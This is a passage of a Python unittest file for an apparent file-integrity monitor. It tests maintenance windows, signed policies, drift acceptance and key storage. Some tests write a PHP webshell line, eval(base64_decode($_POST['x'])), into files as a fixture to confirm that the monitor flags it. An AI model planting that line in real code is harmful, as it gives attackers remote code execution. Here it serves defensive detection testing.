                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                (root / "conf" / "service.yaml").write_text("port: 9090\n", encoding="utf-8")
                self.assertTrue(
                    [
                        s
                        for s in ais.scan_once().innate_signals
                        if Path(s.target).name == "service.yaml"
                    ],
                    "the change is reported while the window is open",
                )

                time.sleep(1.8)  # the window closes
                accepted = ais.scan_once()
                self.assertEqual(
                    [s for s in accepted.innate_signals if Path(s.target).name == "service.yaml"],
                    [],
                )
                self.assertTrue(accepted.merkle_intact)
                self.assertEqual(len(ais.fim.accepted_windows), 1)
                payload = json.loads(ais.config.baseline_path.read_text(encoding="utf-8"))
                self.assertEqual(
                    len(payload["accepted_windows"]),
                    1,
                    "the spent window must live in the signed baseline, not just memory",
                )
                self.assertTrue(ais.verify_baseline_signature())
            finally:
                ais.close()

            # Same state dir, fresh process: the window is already spent.
            restarted = AegisImmuneSystem(make_cfg())
            try:
                self.assertEqual(len(restarted.fim.accepted_windows), 1)
                self.assertTrue(restarted.status()["baseline_signature_valid"])

                (root / "conf" / "service.yaml").write_text("port: 7070\n", encoding="utf-8")
                hard = {
                    Path(s.target).name
                    for s in restarted.scan_once().innate_signals
                    if s.severity in ("HIGH", "CRITICAL")
                }
                self.assertIn(
                    "service.yaml",
                    hard,
                    "an edit after the window closed must not be blessed by a restarted guard",
                )
                closed = [
                    e
                    for e in restarted.memory.recent_events(30)
                    if e["event_type"] == "maintenance_window_closed"
                ]
                self.assertEqual(
                    len(closed), 1, "a closed window must be accepted once, across restarts"
                )
            finally:
                restarted.close()

    def test_accept_drift_rebaselines_and_audits_the_diff(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_accept_") as tmp:
            root = Path(tmp) / "app"
            (root / "src").mkdir(parents=True)
            (root / "src" / "app.py").write_text("v1\n", encoding="utf-8")
            base = root.resolve()
            cfg = ImmuneConfig(
                watch_paths=[str(root)],
                state_dir=str(Path(tmp) / "state"),
                posture=Posture.MONITOR,
                deploy_polymorphic_honeymesh=False,
                key_backend="file",
                path_roles={str(base / "src" / "*"): "volatile"},
            )
            ais = AegisImmuneSystem(cfg)
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                (root / "src" / "app.py").write_text("v2\n", encoding="utf-8")
                (root / "src" / "created.conf").write_text("fresh\n", encoding="utf-8")

                drift = ais.scan_once()
                self.assertFalse(drift.merkle_intact)
                self.assertEqual(drift.tolerated_files, 2)
                self.assertEqual(ais.status()["tolerated_files"], 2)

                result = ais.accept_drift()
                self.assertEqual(result["accepted"], 2)
                self.assertEqual([Path(p).name for p in result["modified"]], ["app.py"])
                self.assertEqual([Path(p).name for p in result["added"]], ["created.conf"])
                self.assertNotEqual(result["previous_merkle_root"], result["merkle_root"])
                self.assertTrue(ais.verify_baseline_signature())

                settled = ais.scan_once()
                self.assertTrue(settled.merkle_intact, "accepted state must match the baseline")
                self.assertEqual(settled.tolerated_files, 0)
                self.assertEqual(ais.status()["tolerated_files"], 0)
                self.assertFalse(
                    [s for s in settled.innate_signals if Path(s.target).name.startswith("app.py")]
                )

                accepted = [
                    e for e in ais.memory.recent_events(30) if e["event_type"] == "drift_accepted"
                ]
                self.assertEqual(len(accepted), 1)
                payload = accepted[0]["payload"]
                self.assertEqual(payload["accepted"], 2)
                self.assertEqual((payload["added_count"], payload["modified_count"]), (1, 1))
                app = next(p for p in payload["paths"] if Path(p["path"]).name == "app.py")
                self.assertEqual(app["role"], "volatile")
                self.assertTrue(app["previous_sha256"])
                self.assertNotEqual(app["previous_sha256"], app["sha256"])

                # Nothing is tolerated any more, so a second accept is a no-op.
                self.assertEqual(ais.accept_drift()["accepted"], 0)
            finally:
                ais.close()

    def test_signed_policy_refuses_tampering_and_can_be_resigned(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_policy_") as tmp:
            root = Path(tmp) / "app"
            (root / "src").mkdir(parents=True)
            (root / "src" / "app.py").write_text("v1\n", encoding="utf-8")
            state = Path(tmp) / "state"
            base = root.resolve()
            role_glob = str(base / "src" / "*")

            def make_cfg(roles: dict | None = None) -> ImmuneConfig:
                return ImmuneConfig(
                    watch_paths=[str(root)],
                    state_dir=str(state),
                    posture=Posture.MONITOR,
                    deploy_polymorphic_honeymesh=False,
                    key_backend="file",
                    path_roles={role_glob: "volatile"} if roles is None else roles,
                )

            ais = AegisImmuneSystem(make_cfg())
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                self.assertTrue(Path(ais.config.policy_path).exists())
                self.assertTrue(Path(ais.config.policy_sig_path).exists())
                events = [e["event_type"] for e in ais.memory.recent_events(20)]
                self.assertIn("policy_signed", events)
            finally:
                ais.close()

            # Declaring another directory volatile is exactly the attack: the MAC refuses it.
            policy_path = state / "authorized_policy.json"
            document = json.loads(policy_path.read_text(encoding="utf-8"))
            document["path_roles"][str(base / "web" / "*")] = "volatile"
            policy_path.write_text(json.dumps(document, indent=2, sort_keys=True), encoding="utf-8")
            with self.assertRaises(PolicyIntegrityError):
                AegisImmuneSystem(make_cfg())
            refused = subprocess.run(
                [sys.executable, "-m", "aegis_immune", "--state-dir", str(state), "--key-backend", "file", "status"],
                capture_output=True,
                text=True,
                cwd=str(Path(__file__).resolve().parent.parent),
            )
            self.assertEqual(refused.returncode, 2)
            self.assertIn("does not verify", refused.stdout)

            # Re-signing is the authorized way to change it, and requires the master key.
            resigned = subprocess.run(
                [
                    sys.executable,
                    "-m",
                    "aegis_immune",
                    "--state-dir",
                    str(state),
                    "--key-backend",
                    "file",
                    "--role",
                    f"{role_glob}=volatile",
                    "--role",
                    f"{base / 'web' / '*'}=volatile",
                    "policy-sign",
                ],
                capture_output=True,
                text=True,
                cwd=str(Path(__file__).resolve().parent.parent),
            )
            self.assertEqual(resigned.returncode, 0, resigned.stderr)
            self.assertIn("Signed authorized-change policy", resigned.stdout)

            reopened = AegisImmuneSystem(make_cfg({}))
            try:
                # Signed values are authoritative even when the flags say nothing.
                self.assertEqual(reopened.config.path_role(str(base / "web" / "x.php")), "volatile")
            finally:
                reopened.close()

            # A flag cannot widen the signed policy; the request is recorded, not obeyed.
            overridden = AegisImmuneSystem(make_cfg({role_glob: "immutable"}))
            try:
                self.assertEqual(overridden.config.path_role(role_glob.replace("*", "app.py")), "volatile")
                self.assertIn(
                    "policy_request_ignored",
                    [e["event_type"] for e in overridden.memory.recent_events(20)],
                )
            finally:
                overridden.close()

            # A baseline whose policy was deleted is a refusal, not a fallback to flags.
            policy_path.unlink()
            with self.assertRaises(PolicyIntegrityError):
                AegisImmuneSystem(make_cfg())

    def test_window_acceptance_never_folds_evidence(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_window_evidence_") as tmp:
            root = Path(tmp) / "app"
            (root / "conf").mkdir(parents=True)
            (root / "conf" / "service.yaml").write_text("port: 8080\n", encoding="utf-8")
            (root / "conf" / "util.cfg").write_text("retries=3\n", encoding="utf-8")
            (root / "conf" / "decoy.cache").write_text("harmless\n", encoding="utf-8")
            (root / "conf" / "secret.bin").write_bytes(b"0" * 4096)
            base = root.resolve()
            opened = time.time()
            cfg = ImmuneConfig(
                watch_paths=[str(root)],
                state_dir=str(Path(tmp) / "state"),
                posture=Posture.MONITOR,
                deploy_polymorphic_honeymesh=False,
                key_backend="file",
                # Already expired: the first scan after the edits accepts the window.
                maintenance_windows=[
                    {"start": opened - 10.0, "end": opened - 1.0, "paths": [str(base / "conf" / "*")]}
                ],
            )
            ais = AegisImmuneSystem(cfg)
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                # Stand-in for a polymorphic decoy: any change to one is never acceptable.
                decoy = base / "conf" / "decoy.cache"
                ais.fim.baseline[str(decoy)].is_canary = True
                ais._save_baseline()
                decoy_sha = ais.fim.baseline[str(decoy)].sha256
                cfg_sha = ais.fim.baseline[str(base / "conf" / "util.cfg")].sha256

                decoy.write_text("tampered decoy\n", encoding="utf-8")
                (root / "conf" / "service.yaml").write_text("port: 9090\n", encoding="utf-8")
                (root / "conf" / "util.cfg").write_text(
                    "eval(base64_decode($_POST['x']));\n", encoding="utf-8"
                )
                (root / "conf" / "secret.bin").write_bytes(os.urandom(4096))
                secret = base / "conf" / "secret.bin"
                secret_sha = ais.fim.baseline[str(secret)].sha256

                report = ais.scan_once()
                names = {
                    Path(s.target).name
                    for s in report.innate_signals
                    if s.severity in ("HIGH", "CRITICAL")
                }
                self.assertNotIn("service.yaml", names, "an ordinary deploy change is accepted")
                self.assertIn("decoy.cache", names, "a decoy is never folded")
                self.assertIn("util.cfg", names, "payload bytes are never folded")
                self.assertIn("secret.bin", names, "a ransomware-shaped rewrite is never folded")

                self.assertEqual(ais.fim.baseline[str(decoy)].sha256, decoy_sha)
                self.assertEqual(ais.fim.baseline[str(base / "conf" / "util.cfg")].sha256, cfg_sha)
                self.assertEqual(ais.fim.baseline[str(secret)].sha256, secret_sha)

                closed = [
                    e
                    for e in ais.memory.recent_events(30)
                    if e["event_type"] == "maintenance_window_closed"
                ]
                self.assertTrue(closed)
                self.assertEqual(
                    {Path(p).name for p in closed[-1]["payload"]["accepted_paths"]},
                    {"service.yaml"},
                    "the audit must name exactly what was folded",
                )

                again = {
                    Path(s.target).name
                    for s in ais.scan_once().innate_signals
                    if s.severity in ("HIGH", "CRITICAL")
                }
                self.assertTrue(
                    {"decoy.cache", "util.cfg", "secret.bin"} <= again,
                    "refused evidence must keep alerting, not fade after one cycle",
                )

                # Nor is a decoy removal explained away by the next window to close.
                cfg.maintenance_windows = [
                    {
                        "start": opened - 30.0,
                        "end": opened - 20.0,
                        "paths": [str(base / "conf" / "*")],
                    }
                ]
                decoy.unlink()
                removed = ais.scan_once()
                self.assertIn(
                    "honeymesh_deleted",
                    {s.kind for s in removed.innate_signals if Path(s.target) == decoy},
                )
                self.assertIn(
                    str(decoy), ais.fim.baseline, "a decoy removal must not be pruned from the baseline"
                )
            finally:
                ais.close()

    def test_window_accepts_mode_change_and_records_it(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_window_mode_") as tmp:
            root = Path(tmp) / "app"
            (root / "conf").mkdir(parents=True)
            target = root / "conf" / "service.yaml"
            target.write_text("port: 8080\n", encoding="utf-8")
            base = root.resolve()
            opened = time.time()

            def scope() -> list:
                return [{"start": opened - 10.0, "end": opened - 1.0, "paths": [str(base / "conf" / "*")]}]

            cfg = ImmuneConfig(
                watch_paths=[str(root)],
                state_dir=str(Path(tmp) / "state"),
                posture=Posture.MONITOR,
                deploy_polymorphic_honeymesh=False,
                key_backend="file",
                maintenance_windows=scope(),
            )
            ais = AegisImmuneSystem(cfg)
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                os.chmod(target, 0o664)
                first = ais.scan_once()
                self.assertNotIn(
                    "permission_changed",
                    {s.kind for s in first.innate_signals},
                    "an accepted mode must not re-signal",
                )
                self.assertEqual(ais.fim.baseline[str(base / "conf" / "service.yaml")].mode & 0o7777, 0o664)
                closed = [
                    e
                    for e in ais.memory.recent_events(30)
                    if e["event_type"] == "maintenance_window_closed"
                ][-1]
                self.assertEqual(closed["payload"]["permission_count"], 1)
                self.assertEqual(closed["payload"]["permission_changes"][0]["to"], "0o664")
                self.assertNotIn(
                    "permission_changed", {s.kind for s in ais.scan_once().innate_signals}
                )

                # A setuid bit is never folded: the escalation keeps firing.
                cfg.maintenance_windows = [
                    {"start": opened - 30.0, "end": opened - 20.0, "paths": [str(base / "conf" / "*")]}
                ]
                os.chmod(target, 0o4755)
                escalated = {
                    s.kind for s in ais.scan_once().innate_signals if Path(s.target) == base / "conf" / "service.yaml"
                }
                self.assertIn("permission_escalation", escalated)
                self.assertEqual(
                    ais.fim.baseline[str(base / "conf" / "service.yaml")].mode & 0o7777, 0o664
                )
                still = {
                    s.kind for s in ais.scan_once().innate_signals if Path(s.target) == base / "conf" / "service.yaml"
                }
                self.assertIn("permission_escalation", still, "an escalation must not be accepted later")
            finally:
                ais.close()

    def test_window_that_closed_quietly_is_still_spent(self) -> None:
        """A window with no changes inside it must still be recorded as accepted.

        Otherwise the next process re-opens it and folds a later edit into the baseline,
        which is the same silent blessing one restart later.
        """
        with tempfile.TemporaryDirectory(prefix="aegis_window_quiet_") as tmp:
            root = Path(tmp) / "app"
            (root / "conf").mkdir(parents=True)
            (root / "conf" / "service.yaml").write_text("port: 8080\n", encoding="utf-8")
            base = root.resolve()
            opened = time.time()

            def make_cfg() -> ImmuneConfig:
                return ImmuneConfig(
                    watch_paths=[str(root)],
                    state_dir=str(Path(tmp) / "state"),
                    posture=Posture.MONITOR,
                    deploy_polymorphic_honeymesh=False,
                    key_backend="file",
                    # Already over when the engine starts, and nothing was edited inside it.
                    maintenance_windows=[
                        {
                            "start": opened - 10.0,
                            "end": opened - 1.0,
                            "paths": [str(base / "conf" / "*")],
                        }
                    ],
                )

            ais = AegisImmuneSystem(make_cfg())
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                first = ais.scan_once()
                self.assertEqual(
                    [s for s in first.innate_signals if Path(s.target).name == "service.yaml"],
                    [],
                )
                self.assertEqual(len(ais.fim.accepted_windows), 1)
                self.assertEqual(first.tolerated_files, 0)
            finally:
                ais.close()

            restarted = AegisImmuneSystem(make_cfg())
            try:
                (root / "conf" / "service.yaml").write_text("port: 7070\n", encoding="utf-8")
                hard = {
                    Path(s.target).name
                    for s in restarted.scan_once().innate_signals
                    if s.severity in ("HIGH", "CRITICAL")
                }
                self.assertIn("service.yaml", hard)
            finally:
                restarted.close()

    def test_expired_window_accepts_deletions_it_allowed(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_window_del_") as tmp:
            root = Path(tmp) / "app"
            (root / "bin").mkdir(parents=True)
            (root / "conf").mkdir()
            (root / "bin" / "run.sh").write_text("#!/bin/sh\necho run\n", encoding="utf-8")
            (root / "conf" / "service.yaml").write_text("port: 8080\n", encoding="utf-8")
            base = root.resolve()
            opened = time.time()
            cfg = ImmuneConfig(
                watch_paths=[str(root)],
                state_dir=str(Path(tmp) / "state"),
                posture=Posture.MONITOR,
                deploy_polymorphic_honeymesh=False,
                key_backend="file",
                maintenance_windows=[
                    {"start": opened, "end": opened + 1.5, "paths": [str(base / "bin" / "*")]}
                ],
            )
            ais = AegisImmuneSystem(cfg)
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                (root / "bin" / "run.sh").unlink()

                during = [
                    s for s in ais.scan_once().innate_signals if Path(s.target).name == "run.sh"
                ]
                self.assertTrue(during, "a removal inside the window must still be reported")
                self.assertEqual({s.kind for s in during}, {"file_deleted_during_maintenance"})
                self.assertTrue(all(s.severity == "LOW" for s in during))

                time.sleep(1.8)  # the window closes
                after = ais.scan_once()
                self.assertEqual(
                    [s for s in after.innate_signals if Path(s.target).name == "run.sh"],
                    [],
                    "an expired window must accept its scoped deletion, not re-alert",
                )
                self.assertNotIn("file_deleted", {s.kind for s in after.innate_signals})
                self.assertTrue(after.merkle_intact)
                self.assertNotIn(str(base / "bin" / "run.sh"), ais.fim.baseline)
                self.assertEqual(
                    [s for s in ais.scan_once().innate_signals if Path(s.target).name == "run.sh"],
                    [],
                    "an accepted deletion must not be re-decided every cycle",
                )
                closed = [
                    e
                    for e in ais.memory.recent_events(30)
                    if e["event_type"] == "maintenance_window_closed"
                ]
                self.assertTrue(closed, "the acceptance must be audited")
                self.assertIn("run.sh", json.dumps(closed[-1]))

                # A removal outside the window's scope is still tampering.
                (root / "conf" / "service.yaml").unlink()
                hard = {
                    Path(s.target).name
                    for s in ais.scan_once().innate_signals
                    if s.severity in ("HIGH", "CRITICAL")
                }
                self.assertIn("service.yaml", hard)
            finally:
                ais.close()

    def test_prunable_role_accepts_a_removal_and_keeps_it_audited(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_prunable_") as tmp:
            root = Path(tmp) / "app"
            (root / "build").mkdir(parents=True)
            (root / "src").mkdir()
            (root / "build" / "bundle.js").write_text("console.log(1)\n", encoding="utf-8")
            (root / "src" / "util.py").write_text("print(1)\n", encoding="utf-8")
            base = root.resolve()
            cfg = ImmuneConfig(
                watch_paths=[str(root)],
                state_dir=str(Path(tmp) / "state"),
                posture=Posture.MONITOR,
                deploy_polymorphic_honeymesh=False,
                key_backend="file",
                path_roles={
                    str(base / "build" / "*"): "prunable",
                    str(base / "src" / "*"): "volatile",
                },
            )
            ais = AegisImmuneSystem(cfg)
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                (root / "build" / "bundle.js").unlink()
                (root / "src" / "util.py").unlink()

                first = ais.scan_once()
                self.assertEqual(
                    [d["path"] for d in first.accepted_deletions],
                    [str(base / "build" / "bundle.js")],
                )
                self.assertNotIn(str(base / "build" / "bundle.js"), ais.fim.baseline)
                hard = {
                    Path(s.target).name
                    for s in first.innate_signals
                    if s.severity in ("HIGH", "CRITICAL")
                }
                self.assertEqual(hard, {"util.py"}, "only prunable paths may be removed")

                quiet = ais.scan_once()
                self.assertEqual(quiet.accepted_deletions, [])
                self.assertEqual(
                    [s for s in quiet.innate_signals if Path(s.target).name == "bundle.js"], []
                )
                self.assertIn(
                    "deletion_accepted",
                    [e["event_type"] for e in ais.memory.recent_events(30)],
                )
            finally:
                ais.close()

    def test_tolerated_gauge_is_unknown_until_a_scan_records_it(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_gauge_") as tmp:
            root = Path(tmp) / "app"
            root.mkdir()
            (root / "a.txt").write_text("x\n", encoding="utf-8")
            cfg = ImmuneConfig(
                watch_paths=[str(root)],
                state_dir=str(Path(tmp) / "state"),
                posture=Posture.MONITOR,
                deploy_polymorphic_honeymesh=False,
                key_backend="file",
            )
            ais = AegisImmuneSystem(cfg)
            try:
                before = ais.status()
                self.assertFalse(
                    before["tolerated_known"],
                    "a state dir with no recorded scan must not read as zero tolerated",
                )
                self.assertEqual(before["tolerated_files"], 0)
                self.assertEqual(before["tolerated_paths"], [])

                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                after = ais.status()
                self.assertTrue(after["tolerated_known"])
                self.assertEqual(after["tolerated_files"], 0)
            finally:
                ais.close()

    def test_key_and_state_permission_drift_alert_once(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_keydrift_") as tmp:
            root = Path(tmp) / "app"
            root.mkdir()
            (root / "config.yaml").write_text("mode: prod\n", encoding="utf-8")
            state = Path(tmp) / "state"
            ais = AegisImmuneSystem(
                ImmuneConfig(
                    watch_paths=[str(root)],
                    state_dir=str(state),
                    posture=Posture.MONITOR,
                    deploy_polymorphic_honeymesh=False,
                    key_backend="file",
                )
            )
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                self.assertEqual(ais.key_store.backend, "file")
                self.assertEqual(ais.key_store.posture_findings(force=True), [])

                os.chmod(state, 0o755)
                os.chmod(state / "master.key", 0o644)
                ais.key_store.posture_findings(force=True)

                first = ais.scan_once()
                severities = {s.kind: s.severity for s in first.innate_signals}
                self.assertEqual(severities.get("state_dir_permissions_drift"), "HIGH")
                self.assertEqual(severities.get("master_key_permissions_drift"), "CRITICAL")
                self.assertFalse(first.self_integrity_ok)

                # Standing drift is reported on transition, not repeated every cycle.
                second = ais.scan_once()
                self.assertNotIn(
                    "state_dir_permissions_drift", {s.kind for s in second.innate_signals}
                )

                # Repairing the drift re-arms the alert for a future recurrence.
                os.chmod(state, 0o700)
                os.chmod(state / "master.key", 0o600)
                ais.key_store.posture_findings(force=True)
                ais.scan_once()
                os.chmod(state, 0o755)
                ais.key_store.posture_findings(force=True)
                third = ais.scan_once()
                self.assertIn(
                    "state_dir_permissions_drift", {s.kind for s in third.innate_signals}
                )
            finally:
                ais.close()

    def test_passphrase_backend_derives_stable_key_and_rejects_wrong_passphrase(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_passphrase_") as tmp:
            state = Path(tmp) / "state"
            state.mkdir()
            key_path = state / "master.key"

            first = MasterKeyStore(state, key_path, backend="passphrase", passphrase="correct horse battery")
            key = first.get()
            self.assertEqual(first.backend, "passphrase")
            self.assertEqual(len(key), 32)
            self.assertFalse(key_path.exists(), "passphrase mode must not leave a key file behind")

            second = MasterKeyStore(state, key_path, backend="passphrase", passphrase="correct horse battery")
            self.assertEqual(second.get(), key, "derivation must be deterministic across processes")

            wrong = MasterKeyStore(state, key_path, backend="passphrase", passphrase="correct horse batterY")
            with self.assertRaises(RuntimeError):
                wrong.get()

    def test_legacy_key_migrates_into_keychain_without_changing_the_key(self) -> None:
        class FakeKeychain:
            service = "aegis-immune"
            account = "test-account"

            def __init__(self) -> None:
                self.value = None

            def available(self) -> bool:
                return True

            def load(self):
                return self.value

            def store(self, key: bytes) -> bool:
                self.value = key
                return True

            def delete(self) -> bool:
                self.value = None
                return True

        with tempfile.TemporaryDirectory(prefix="aegis_migrate_") as tmp:
            state = Path(tmp) / "state"
            state.mkdir()
            os.chmod(state, 0o700)
            legacy = state / "master.key"
            original = bytes(range(32))
            legacy.write_bytes(original)

            keychain = FakeKeychain()
            store = MasterKeyStore(state, legacy, backend="keychain", keychain=keychain)
            key = store.get()

            self.assertEqual(key, original, "migration must preserve the key, not rotate it")
            self.assertEqual(keychain.value, original)
            self.assertEqual(store.backend, "keychain")
            self.assertTrue(store.migrated_from_file)
            self.assertFalse(legacy.exists(), "the plaintext key must be removed after migration")
            self.assertTrue((state / "master.key.migrated.json").exists())
            self.assertEqual(store.posture_findings(force=True), [])

    def test_refuses_to_generate_a_new_key_over_existing_state(self) -> None:
        class EmptyKeychain:
            service = "aegis-immune"
            account = "test-account"

            def available(self) -> bool:
                return True

            def load(self):
                return None

            def store(self, key: bytes) -> bool:
                return True

        with tempfile.TemporaryDirectory(prefix="aegis_nokey_") as tmp:
            state = Path(tmp) / "state"
            state.mkdir()
            os.chmod(state, 0o700)
            # Simulate a moved directory or a deleted keychain entry: data exists, key does not.
            (state / "immune_memory.db").write_bytes(b"existing audit chain")
            store = MasterKeyStore(state, state / "master.key", backend="auto", keychain=EmptyKeychain())
            with self.assertRaises(RuntimeError):
                store.get()
            self.assertFalse(
                (state / "master.key").exists(),
                "a refusal must not leave a replacement key behind",
            )


class TestMaintenanceWindowScope(unittest.TestCase):
    def test_empty_scope_is_rejected_and_star_is_the_whole_tree(self) -> None:
        from aegis_immune.cli import _parse_maintenance_window
        from aegis_immune.config import normalize_window_scopes, window_scope_matches

        # An empty scope covers nothing; only an explicit `*` is the whole tree.
        self.assertFalse(window_scope_matches([], "/tmp/app/main.py"))
        self.assertTrue(window_scope_matches(["*"], "/tmp/app/main.py"))

        for spec in ("30:", "30: , "):
            with self.assertRaises(SystemExit) as raised:
                _parse_maintenance_window(spec)
            self.assertIn("*", str(raised.exception))
        self.assertEqual(_parse_maintenance_window("30:*")[0]["paths"], ["*"])

        with tempfile.TemporaryDirectory(prefix="aegis_window_scope_") as tmp:
            with self.assertRaises(ValueError):
                ImmuneConfig(
                    watch_paths=[tmp],
                    state_dir=str(Path(tmp) / "state"),
                    maintenance_windows=[{"start": 0.0, "end": 1.0, "paths": []}],
                )
            with self.assertRaises(ValueError):
                ImmuneConfig(
                    watch_paths=[tmp],
                    state_dir=str(Path(tmp) / "state"),
                    maintenance_windows=[{"start": 0.0, "end": 1.0, "paths": ["  "]}],
                )
            self.assertEqual(
                normalize_window_scopes([{"paths": ["*"]}], [tmp])[0]["paths"], ["*"]
            )

    def test_signed_policy_with_an_empty_window_scope_is_refused(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_window_policy_") as tmp:
            root = Path(tmp) / "app"
            (root / "docs").mkdir(parents=True)
            (root / "docs" / "notes.md").write_text("notes\n", encoding="utf-8")
            opened = time.time()
            cfg = ImmuneConfig(
                watch_paths=[str(root)],
                state_dir=str(Path(tmp) / "state"),
                posture=Posture.MONITOR,
                deploy_polymorphic_honeymesh=False,
                key_backend="file",
                maintenance_windows=[
                    {"start": opened - 1.0, "end": opened + 60.0, "paths": ["docs/*"]}
                ],
            )
            ais = AegisImmuneSystem(cfg)
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
            finally:
                ais.close()

            document = json.loads(cfg.policy_path.read_text(encoding="utf-8"))
            document["maintenance_windows"][0]["paths"] = []
            raw = json.dumps(document, indent=2, sort_keys=True).encode("utf-8")
            cfg.policy_path.write_bytes(raw)
            cfg.policy_sig_path.write_text(
                sign_bytes(ais._policy_key, raw), encoding="utf-8"
            )
            with self.assertRaises(PolicyIntegrityError):
                AegisImmuneSystem(cfg)


class TestAcceptDriftGates(unittest.TestCase):
    def _volatile_target(self, tmp: str):
        root = Path(tmp) / "app"
        (root / "web").mkdir(parents=True)
        target = root / "web" / "catalog.php"
        target.write_text("<?php echo 'ok';\n", encoding="utf-8")
        base = root.resolve()
        cfg = ImmuneConfig(
            watch_paths=[str(root)],
            state_dir=str(Path(tmp) / "state"),
            posture=Posture.MONITOR,
            deploy_polymorphic_honeymesh=False,
            key_backend="file",
            path_roles={str(base / "web" / "*.php"): "volatile"},
        )
        ais = AegisImmuneSystem(cfg)
        ais.train(sample_rounds=1, sample_delay_sec=0.0)
        return cfg, root, target, ais

    def test_dry_run_plans_without_writing_and_matches_commit(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_accept_dry_") as tmp:
            cfg, _root, target, ais = self._volatile_target(tmp)
            try:
                key = str(target.resolve())
                baseline_before = cfg.baseline_path.read_bytes()
                audit_before = ais.status()["audit_chain_entries"]
                target.write_text("<?php echo 'v2';\n", encoding="utf-8")

                preview = ais.preview_accept_drift()
                self.assertTrue(preview["dry_run"])
                self.assertEqual(preview["accepted"], 1)
                self.assertEqual(preview["modified"], [key])
                self.assertEqual(preview["added"], [])
                self.assertNotEqual(
                    preview["previous_merkle_root"], preview["merkle_root"]
                )
                self.assertEqual(preview["paths"][0]["role"], "volatile")
                self.assertEqual(preview["paths"][0]["path"], key)
                # Nothing was committed or recorded by the preview.
                self.assertEqual(cfg.baseline_path.read_bytes(), baseline_before)
                self.assertEqual(ais.status()["audit_chain_entries"], audit_before)
                self.assertEqual(ais.memory.count_events("drift_accepted"), 0)

                # The preview is the decision: the real accept folds the same diff/root.
                committed = ais.accept_drift()
                self.assertEqual(committed["accepted"], preview["accepted"])
                self.assertEqual(committed["paths"], preview["paths"])
                self.assertEqual(committed["merkle_root"], preview["merkle_root"])
                self.assertNotEqual(cfg.baseline_path.read_bytes(), baseline_before)
            finally:
                ais.close()

    def test_cli_dry_run_prints_the_diff_and_leaves_state_alone(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_accept_cli_dry_") as tmp:
            cfg, root, target, ais = self._volatile_target(tmp)
            key = str(target.resolve())
            original_sha = ais.fim.baseline[key].sha256
            try:
                target.write_text("<?php echo 'v2';\n", encoding="utf-8")
                new_sha = hashlib.sha256(target.read_bytes()).hexdigest()
                baseline_before = cfg.baseline_path.read_bytes()
            finally:
                ais.close()

            run = subprocess.run(
                [
                    sys.executable,
                    "-m",
                    "aegis_immune",
                    "--state-dir",
                    str(cfg.state_dir),
                    "--key-backend",
                    "file",
                    "accept",
                    "--dry-run",
                    "--watch",
                    str(root),
                ],
                capture_output=True,
                text=True,
                cwd=str(Path(__file__).resolve().parent.parent),
            )
            self.assertEqual(run.returncode, 0, run.stderr)
            self.assertIn("[DRY RUN] Would accept 1 tolerated change(s)", run.stdout)
            self.assertIn(f"~ {key} (volatile) {original_sha[:12]} -> {new_sha[:12]}", run.stdout)
            self.assertIn("merkle ", run.stdout)
            self.assertIn(" -> ", run.stdout)
            self.assertEqual(cfg.baseline_path.read_bytes(), baseline_before)

            check = AegisImmuneSystem(cfg)
            try:
                self.assertEqual(check.fim.baseline[key].sha256, original_sha)
                self.assertEqual(check.memory.count_events("drift_accepted"), 0)
            finally:
                check.close()

    def test_tolerated_payload_is_refused_and_keeps_alerting(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_accept_gate_") as tmp:
            root = Path(tmp) / "app"
            (root / "web").mkdir(parents=True)
            target = root / "web" / "catalog.php"
            target.write_text("<?php echo 'ok';\n", encoding="utf-8")
            base = root.resolve()
            cfg = ImmuneConfig(
                watch_paths=[str(root)],
                state_dir=str(Path(tmp) / "state"),
                posture=Posture.MONITOR,
                deploy_polymorphic_honeymesh=False,
                key_backend="file",
                path_roles={str(base / "web" / "*.php"): "volatile"},
            )
            ais = AegisImmuneSystem(cfg)
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                baseline_sha = ais.fim.baseline[str(target.resolve())].sha256
                # Tolerated by the path role, but the bytes are a known TLR payload.
                target.write_text(
                    "<?php eval(base64_decode($_POST['x'])); ?>\n", encoding="utf-8"
                )
                first = ais.scan_once()
                self.assertIn(
                    "catalog.php", {Path(p["path"]).name for p in first.tolerated_paths}
                )
                self.assertTrue(
                    [
                        s
                        for s in first.innate_signals
                        if Path(str(s.target)) == target.resolve() and s.severity == "CRITICAL"
                    ],
                    "the payload must already be flagged while it is tolerated",
                )

                result = ais.accept_drift()
                self.assertEqual(result["accepted"], 0)
                self.assertEqual(result["refused"], [str(target.resolve())])
                self.assertEqual(
                    ais.fim.baseline[str(target.resolve())].sha256,
                    baseline_sha,
                    "accept must not bless payload bytes",
                )
                self.assertEqual(ais.memory.count_events("drift_accepted"), 0)

                second = ais.scan_once()
                self.assertTrue(
                    [
                        s
                        for s in second.innate_signals
                        if Path(str(s.target)) == target.resolve() and s.severity == "CRITICAL"
                    ],
                    "a refused payload must keep alerting",
                )
            finally:
                ais.close()


class TestPolicyPersistence(unittest.TestCase):
    def test_install_service_signs_the_policy_into_the_state_dir(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_install_") as tmp:
            root = Path(tmp) / "app"
            (root / "src").mkdir(parents=True)
            (root / "src" / "app.py").write_text("v1\n", encoding="utf-8")
